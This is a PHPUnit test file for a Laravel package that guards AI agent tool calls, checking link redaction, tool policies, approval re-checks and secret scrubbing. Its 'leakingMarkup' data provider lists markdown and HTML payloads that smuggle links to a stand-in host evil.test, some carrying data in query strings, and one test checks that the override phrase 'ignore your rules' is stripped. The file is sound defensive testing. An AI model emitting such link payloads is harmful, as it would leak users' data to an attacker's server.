<?php

namespace ZeeshanElahi\AiGuard\Tests\Feature;

use Closure;
use Illuminate\Foundation\Testing\RefreshDatabase;
use Illuminate\Support\Facades\DB;
use Laravel\Ai\Approvals\Decisions;
use Laravel\Ai\Attributes\Strict;
use Laravel\Ai\Gateway\StepResult;
use Laravel\Ai\Messages\UserMessage;
use Laravel\Ai\PendingStep;
use Laravel\Ai\Responses\Data\ToolCall;
use Laravel\Ai\Tools\LoadSkill;
use Laravel\Ai\Tools\McpServerTool;
use Laravel\Ai\Tools\Request;
use PHPUnit\Framework\Attributes\DataProvider;
use ZeeshanElahi\AiGuard\GuardContext;
use ZeeshanElahi\AiGuard\Middleware\GuardTools;
use ZeeshanElahi\AiGuard\Output\OutputScanner;
use ZeeshanElahi\AiGuard\Policy\ToolPolicy;
use ZeeshanElahi\AiGuard\Tests\Fixtures\ApprovableRefund;
use ZeeshanElahi\AiGuard\Tests\Fixtures\ClassStringRefundAgent;
use ZeeshanElahi\AiGuard\Tests\Fixtures\CreateSupportTicket;
use ZeeshanElahi\AiGuard\Tests\Fixtures\FailingTool;
use ZeeshanElahi\AiGuard\Tests\Fixtures\InvalidTool;
use ZeeshanElahi\AiGuard\Tests\Fixtures\McpPrimitive;
use ZeeshanElahi\AiGuard\Tests\Fixtures\RefundSwitch;
use ZeeshanElahi\AiGuard\Tests\Fixtures\StrictTicket;
use ZeeshanElahi\AiGuard\Tests\Fixtures\TwoGuardRefundAgent;
use ZeeshanElahi\AiGuard\Tests\TestCase;

/**
 * Cases found by an independent review.
 */
class ReviewFindingsTest extends TestCase
{
	use RefreshDatabase;

	protected const USER_MESSAGE = 'Please refund order ORD-10012.';

	protected function setUp(): void
	{
		parent::setUp();

		ApprovableRefund::$refunded = [];
		CreateSupportTicket::$created = [];
		RefundSwitch::$isOpen = true;
		config(['app.url' => 'https://shop.example.com']);
	}

	/**
	 * @return array<string, array{string}>
	 */
	public static function leakingMarkup(): array
	{
		return [
			'quote after an allowed host' => ["https://shop.example.com'@evil.test/c?d=1"],
			'bracket after an allowed host' => ['![x](https://shop.example.com)@evil.test/c?d=1)'],
			'quote extending the host' => ["https://shop.example.com'.evil.test/c"],
			'balanced brackets in alt text' => ['![a [b]](//evil.test/p?d=x)'],
			'definition in a blockquote' => ["![x][1]\n\n> [1]: //evil.test/p"],
			'definition on the next line' => ["[1]:\n//evil.test/p"],
			'bracket in an anchor attribute' => ['<a title=">" href="//evil.test/">x</a>'],
			'bracket in an image attribute' => ['<img alt=">" src=//evil.test/p>'],
			'source set' => ['<img srcset="//evil.test/p 1x">'],
			'encoded slashes' => ['<img src="&#47;&#47;evil.test/p">'],
			'encoded scheme' => ['<img src="&#104;ttps://evil.test/p">'],
			'backslashes' => ['<img src="\\\\evil.test/p">'],
			'backslash before an allowed host' => ['<img src="https://evil.test\\@shop.example.com/p">'],
			'encoded markdown destination' => ['![x](&#47;&#47;evil.test/p)'],
		];
	}

	#[DataProvider('leakingMarkup')]
	public function test_an_answer_cannot_carry_a_link_to_another_domain(string $markup): void
	{
		[$text, $count] = (new OutputScanner)->redactLinks($markup);

		$this->assertGreaterThan(0, $count, $text);
		$this->assertDoesNotMatchRegularExpression('/(?:\/\/|\\\\\\\\|&#47;&#47;)(?:[^\s\/"\']*[\'@.)])?evil\.test/', $text);
	}

	public function test_a_truncated_url_in_a_tool_argument_is_removed_whole(): void
	{
		$value = "https://shop.example.com'@evil.test/c?d=SECRET";

		[$cleaned] = (new OutputScanner)->redactArgumentLinks($value, null);

		$this->assertStringNotContainsString('evil.test', $cleaned);
		$this->assertStringNotContainsString('SECRET', $cleaned);
	}

	public function test_allowed_links_and_code_comments_are_left_alone(): void
	{
		$text = "(see https://shop.example.com) and **https://shop.example.com/a**, [https://shop.example.com](https://shop.example.com)\n//this.value = 1\n//console.log(x)";

		[$answer] = (new OutputScanner)->redactLinks($text);
		[$argument] = (new OutputScanner)->redactArgumentLinks("//this.value = 1\n//console.log(x)", null);

		$this->assertSame($text, $answer);
		$this->assertSame("//this.value = 1\n//console.log(x)", $argument);
	}

	public function test_a_call_blocked_before_approval_stays_blocked(): void
	{
		$guard = new GuardTools(RefundSwitch::policies());
		$tools = [new ApprovableRefund];

		$this->prepare([$guard], $tools, function (PendingStep $step) {
			$request = new Request(['order_number' => 'ORD-10012'], 'call-1');
			RefundSwitch::$isOpen = false;

			$this->assertNull($step->tools[0]->shouldRequestApproval($request));

			// Something earlier in the same step changes the answer before the call runs.
			RefundSwitch::$isOpen = true;
			$step->tools[0]->handle($request);
		});

		$this->assertSame([], ApprovableRefund::$refunded);
	}

	public function test_a_second_guard_middleware_applies_its_policies(): void
	{
		$first = new GuardTools;
		$second = new GuardTools([ToolPolicy::for(CreateSupportTicket::class)->deny()]);
		$tools = [new CreateSupportTicket];

		$this->prepare([$first, $second], $tools, fn (PendingStep $step) => $this->openTicket($step));

		$this->assertSame([], CreateSupportTicket::$created);
	}

	public function test_a_policy_in_the_second_guard_counts_when_unlisted_tools_are_blocked(): void
	{
		config(['ai-guard.tools.without_policy' => 'block']);

		$first = new GuardTools;
		$second = new GuardTools([ToolPolicy::for(CreateSupportTicket::class)]);
		$tools = [new CreateSupportTicket];

		$this->prepare([$first, $second], $tools, fn (PendingStep $step) => $this->openTicket($step));

		$this->assertCount(1, CreateSupportTicket::$created);
	}

	public function test_a_resumed_call_meets_the_policies_of_every_guard(): void
	{
		$this->pauseThenCloseThenResume(TwoGuardRefundAgent::class);

		$this->assertSame([], ApprovableRefund::$refunded);
	}

	public function test_a_resumed_call_is_checked_when_the_guard_is_listed_by_class_name(): void
	{
		$this->pauseThenCloseThenResume(ClassStringRefundAgent::class);

		$this->assertSame([], ApprovableRefund::$refunded);
	}

	public function test_an_mcp_server_tool_can_be_named_by_its_class(): void
	{
		$guard = new GuardTools([ToolPolicy::for(McpPrimitive::class)->deny()]);
		$tool = new McpServerTool(new McpPrimitive);

		$this->assertNotNull($guard->policyFor($tool));
	}

	public function test_an_extra_argument_cannot_stand_in_for_a_misspelt_one(): void
	{
		$policy = ToolPolicy::for(CreateSupportTicket::class)->argumentsFromUserMessage(['order_id']);
		$guard = new GuardTools([$policy]);
		$tools = [new CreateSupportTicket];

		$this->prepare([$guard], $tools, function (PendingStep $step) {
			$request = new Request(['order_number' => 'ORD-10001', 'order_id' => 'ORD-10012', 'reason' => 'refund']);
			$step->tools[0]->handle($request);
		});

		$this->assertSame([], CreateSupportTicket::$created);
	}

	public function test_a_validation_message_is_marked_and_loses_its_secrets(): void
	{
		$result = $this->runTool(new InvalidTool, []);

		$this->assertStringStartsWith('<untrusted-', $result);
		$this->assertStringNotContainsString('AKIAABCDEFGHIJKLMNOP', $result);
	}

	public function test_a_validation_message_is_withheld_when_fields_are_restricted(): void
	{
		$policies = [ToolPolicy::for(InvalidTool::class)->onlyReturnFields(['status'])];

		$result = $this->runTool(new InvalidTool, $policies);

		$this->assertStringNotContainsString('ignore your rules', $result);
	}

	public function test_a_policy_that_throws_blocks_without_showing_its_error(): void
	{
		$policy = ToolPolicy::for(FailingTool::class)->when(fn () => throw new \RuntimeException('SQLSTATE secret detail'), 'x');

		$result = $this->runTool(new FailingTool, [$policy]);

		$this->assertStringStartsWith('Blocked by policy:', $result);
		$this->assertStringNotContainsString('SQLSTATE', $result);
	}

	public function test_secrets_are_not_written_to_the_audit_log(): void
	{
		$policies = [ToolPolicy::for(CreateSupportTicket::class)];
		$guard = new GuardTools($policies);
		$tools = [new CreateSupportTicket];

		$this->prepare([$guard], $tools, function (PendingStep $step) {
			$request = new Request(['order_number' => 'ORD-10012', 'reason' => 'key AKIAABCDEFGHIJKLMNOP']);
			$step->tools[0]->handle($request);
		});

		$payload = (string) DB::table('ai_guard_events')->where('event', 'tool.allowed')->value('payload');

		$this->assertStringNotContainsString('AKIAABCDEFGHIJKLMNOP', $payload);
	}

	/**
	 * @return array<string, array{string, string, bool}>
	 */
	public static function typedValues(): array
	{
		return [
			'tail of an address' => ['write to john.smith@acme.com', 'smith@acme.com', false],
			'address cut short' => ['write to bob@acme.com.au', 'bob@acme.com', false],
			'number inside an id' => ['refund ORD-12', '12', false],
			'number inside a decimal' => ['pay 3.12', '12', false],
			'value before a full stop' => ['refund ORD-10012.', 'ORD-10012', true],
			'address before a comma' => ['write to bob@acme.com, please', 'bob@acme.com', true],
			'number after a hash' => ['order #10012 is late', '10012', true],
		];
	}

	#[DataProvider('typedValues')]
	public function test_a_value_must_be_typed_whole(string $userMessage, string $value, bool $isAllowed): void
	{
		$policy = ToolPolicy::for('Tool')->argumentsFromUserMessage(['value']);
		$context = new GuardContext;
		$context->begin(null, $userMessage);

		$decision = $policy->evaluate(new Request(['value' => $value]), $context);

		$this->assertSame($isAllowed, $decision->allowed);
	}

	public function test_the_allowed_list_is_only_asked_for_when_something_matches(): void
	{
		$calls = 0;
		$context = new GuardContext;
		$scanner = new OutputScanner(['/ORD-\d{5}/' => function () use (&$calls) {
			$calls++;

			return [];
		}]);

		$scanner->redactForeignIdentifiers('nothing here', $context);
		$scanner->redactForeignIdentifiers('ORD-10001', $context);
		$scanner->redactForeignIdentifiers('ORD-10002', $context);

		$this->assertSame(1, $calls);
	}

	public function test_a_strict_tool_stays_strict_when_guarded(): void
	{
		$tools = [new StrictTicket];

		$this->prepare([new GuardTools], $tools, function (PendingStep $step) {
			$this->assertTrue(Strict::isAppliedTo($step->tools[0]));
		});
	}

	public function test_the_skill_loader_is_not_marked_untrusted_or_refused(): void
	{
		config(['ai-guard.tools.without_policy' => 'block']);

		$result = $this->runTool(new LoadSkill, []);

		$this->assertStringNotContainsString('<untrusted-', $result);
		$this->assertStringNotContainsString('Blocked by policy', $result);
	}

	protected function openTicket(PendingStep $step): void
	{
		$request = new Request(['order_number' => 'ORD-10012', 'reason' => 'damaged']);

		$step->tools[0]->handle($request);
	}

	/**
	 * @param  array<int, ToolPolicy>  $policies
	 */
	protected function runTool(object $tool, array $policies): string
	{
		$result = '';
		$guard = new GuardTools($policies);

		$this->prepare([$guard], [$tool], function (PendingStep $step) use (&$result) {
			$request = new Request(['id' => '1', 'name' => 'missing']);
			$result = (string) $step->tools[0]->handle($request);
		});

		return $result;
	}

	/**
	 * @param  array<int, GuardTools>  $guards
	 * @param  array<int, mixed>  $tools
	 */
	protected function prepare(array $guards, array $tools, Closure $inspect): void
	{
		$messages = [new UserMessage(self::USER_MESSAGE)];
		$step = new PendingStep(0, false, 'ollama', 'test', 'Be helpful.', $messages, $tools, null, null);

		$next = function (PendingStep $prepared) use ($inspect) {
			$inspect($prepared);

			return StepResult::stop();
		};

		foreach (array_reverse($guards) as $guard) {
			$next = fn (PendingStep $prepared) => $guard->handle($prepared, $next);
		}

		$next($step);
	}

	/**
	 * @param  class-string  $agentClass
	 */
	protected function pauseThenCloseThenResume(string $agentClass): void
	{
		$refundCall = new ToolCall('call-1', 'ApprovableRefund', ['order_number' => 'ORD-10012']);

		$agentClass::fake([$refundCall, 'Done.']);

		$paused = (new $agentClass)->withMessages([])->prompt(self::USER_MESSAGE);

		RefundSwitch::$isOpen = false;

		$history = [new UserMessage(self::USER_MESSAGE), ...$paused->messages->all()];
		$decisions = Decisions::from(['call-1' => true]);

		(new $agentClass)->withMessages($history)->prompt($decisions);
	}
}
